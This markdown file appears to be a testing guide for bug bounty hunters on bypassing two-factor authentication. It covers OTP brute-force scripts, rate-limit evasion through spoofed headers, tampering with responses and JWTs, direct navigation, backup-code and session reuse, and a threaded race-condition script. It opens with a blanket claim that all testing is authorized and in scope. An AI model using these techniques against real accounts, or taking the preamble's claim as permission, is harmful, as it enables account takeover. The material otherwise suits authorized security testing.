# 2FA/MFA Bypass — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **OTP Brute Force** — No rate limiting on OTP verification endpoint
2. **Response Manipulation** — 2FA check result in client-side response body
3. **Direct Navigation** — Authenticated endpoint accessible without completing 2FA step
4. **Backup Code Weakness** — Predictable, reusable, or brute-forceable backup codes
5. **Session Persistence** — Old session tokens remain valid after 2FA is enabled
6. **OAuth/SSO Bypass** — Social login skips 2FA enforcement
7. **API Endpoint Gap** — Mobile/legacy API doesn't enforce 2FA
8. **Remember Device Token** — Weak or reusable device trust cookies
9. **Race Condition** — Concurrent requests bypass OTP attempt counter

## Testing Methodology

### Step 1: OTP Brute Force

**Direct brute force (4-6 digit codes):**
```
# 4-digit: 10,000 possibilities
# 6-digit: 1,000,000 possibilities
# Test rate limiting on /api/verify-otp

POST /api/verify-otp
{"code":"000000"}
{"code":"000001"}
...

# Check: does it lock after N attempts?
# Check: does the OTP rotate after failed attempts?
# Check: is there a time window (TOTP 30s)?
```

**Rate limit bypass techniques:**
```
# IP rotation via headers
X-Forwarded-For: 1.2.3.{1-255}
X-Real-IP: different-each-request
X-Originating-IP: rotate

# Null byte / parameter pollution
{"code":"000000\x00"}
{"code":"000000","code":"000001"}

# Case variation
{"Code":"123456"}
{"CODE":"123456"}

# Endpoint variations
POST /api/v1/verify-otp
POST /api/v2/verify-otp
POST /api/verify-otp/
POST /api/verify-otp?
```

**Logical rate limit bypass (from writeup):**
```
# If rate limit resets on successful action:
1. Enter wrong OTP 4 times (limit is 5)
2. Enter correct password on login (resets counter)
3. Enter wrong OTP 4 more times
4. Repeat until all codes tried
```

### Step 2: Response Manipulation

**Status code manipulation:**
```
# Original response for wrong OTP:
HTTP/1.1 403 Forbidden
{"success":false,"error":"Invalid OTP"}

# Modify in proxy:
HTTP/1.1 200 OK
{"success":true}

# Check if server validates on subsequent requests
# or trusts the client-side 2FA state
```

**Token/flag manipulation:**
```
# If 2FA state stored in JWT:
{"2fa_verified":false} → {"2fa_verified":true}

# If 2FA state in cookie:
Cookie: 2fa_complete=0 → 2fa_complete=1

# If 2FA state in response redirect:
Location: /2fa-verify → Location: /dashboard
```

### Step 3: Direct Navigation Bypass

```
# After entering username/password, skip 2FA page:
1. Login → redirects to /2fa-verify
2. Instead, navigate directly to /dashboard
3. If session is partially authenticated, dashboard may load

# API endpoint bypass:
1. Login via /api/login (get auth token)
2. Skip /api/verify-2fa
3. Use auth token directly on /api/user/profile
```

### Step 4: Backup Code Attacks

```
# Brute force backup codes
# Typical format: 8-char alphanumeric = 36^8 = huge
# But some use: 6-digit numeric = 10^6 = feasible
# Or: 10 codes from limited charset

# Reuse attack:
1. Use backup code to bypass 2FA
2. Try same backup code again
3. If accepted = backup codes not invalidated after use

# Backup code generation predictability:
# Check if codes are sequential
# Check if codes correlate with account ID
# Check if codes are derived from a seed
```

### Step 5: OAuth/SSO 2FA Skip

```
# Normal login: username → password → 2FA → dashboard
# Social login: OAuth → dashboard (skips 2FA!)

# Test all auth paths:
- Password login
- Google OAuth
- Facebook login
- SAML SSO
- Magic link email
- API key auth
- Mobile app auth

# If ANY path skips 2FA after it's enabled = vulnerability
```

### Step 6: Session Token Reuse

```
# Pre-2FA session hijack:
1. Get session before victim enables 2FA
2. Victim enables 2FA
3. Use old session — does it still work?

# Parallel session bypass:
1. Login on device A (before 2FA enabled)
2. Enable 2FA on device B
3. Device A session should be invalidated
4. If not = bypass

# Token from pre-2FA state:
1. Complete login step 1 (password)
2. Get partial auth token
3. Use this token to access resources
4. 2FA never completed but token accepted
```

### Step 7: Race Condition Attacks

```
# Race to bypass attempt counter:
# Send 100 OTP attempts simultaneously
# If counter increments per-request but checks before increment:

import threading
import requests

def try_otp(code):
    requests.post(url, json={"code": code}, cookies=session)

# Send 100 threads with different codes simultaneously
threads = []
for i in range(100):
    code = str(i).zfill(6)
    t = threading.Thread(target=try_otp, args=(code,))
    threads.append(t)
    t.start()
```

### Step 8: TOTP Timing Attacks

```
# TOTP has 30-second windows
# Most servers accept current + previous window
# Some accept current + 2 previous + 1 future = 4 windows
# 4 windows × 30s = 120s of valid codes

# TOTP secret extraction:
# Check if secret shown during setup is in URL/response
# Check if /api/2fa/setup returns secret without re-auth
# Check if QR code URL contains otpauth:// with secret
```

## Advanced Techniques

### Disable 2FA Without Verification
```
# Try disabling 2FA without entering current OTP:
POST /api/settings/2fa/disable
{"confirm": true}

# Try via different API version:
DELETE /api/v1/2fa

# Try via account settings update:
PATCH /api/account
{"two_factor_enabled": false}
```

### Email/SMS Interception Chain
```
# 2FA via SMS → SIM swap or SS7 attack (social engineering)
# 2FA via email → email account takeover first
# 2FA via push → push notification bombing until user approves
```

### Remember Device Token Attacks
```
# Steal remember-device cookie
# Cookie: remember_device=base64(device_id)

# Predict device tokens:
# Is it based on User-Agent hash?
# Is it a sequential ID?
# Can you forge it from known values?

# Replay across accounts:
# Use device token from account A on account B
```

### Downgrade from TOTP to SMS
```
# If both TOTP and SMS are configured:
# Try requesting SMS code instead of TOTP
# SMS may have weaker rate limiting
# SMS codes may be predictable (some use shorter codes)
```

## References
- 2FA Bypass via Logical Rate Limiting Bypass (Jeppe Bonde Weikop)
- Bypassing 2FA leads to account takeover (Hashnode writeup)
- OTP brute force timing windows in TOTP implementations
- Push notification fatigue attack methodology
